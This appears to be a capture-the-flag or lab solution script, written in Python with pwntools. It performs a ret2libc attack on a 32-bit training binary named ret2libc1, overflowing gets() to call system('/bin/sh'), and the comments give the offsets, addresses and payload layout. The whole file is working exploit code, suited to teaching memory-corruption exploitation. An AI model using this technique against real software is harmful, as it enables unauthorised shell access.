#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2libc1
目标程序：ret2libc1 (32位, 开启 NX)
漏洞：main() 中 gets() 栈溢出；二进制中存在 system@plt，且 rodata 段有
      字符串 "/bin/sh"。
利用：覆盖 main 返回地址为 system@plt，按 cdecl 调用约定在栈上布置参数，
      直接构造 system("/bin/sh") 的栈帧：
        [padding][system@plt][占位返回地址][addr("/bin/sh")]
偏移：0x70
system@plt = 0x08048460
"/bin/sh"  = 0x08048720
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')
elf = ELF('./ret2libc1')

offset  = 0x70
system  = elf.plt['system']          # 0x08048460
binsh   = next(elf.search(b'/bin/sh'))  # 0x08048720

io = process('./ret2libc1')
io.recvuntil(b'>_<')

payload  = b'A' * offset
payload += p32(system) + p32(0xdeadbeef) + p32(binsh)
io.sendline(payload)

io.sendline(b'id')
io.sendline(b'echo ===PWNED_ret2libc1===')
io.sendline(b'exit')
print(io.recvall(timeout=8).decode(errors='ignore'))
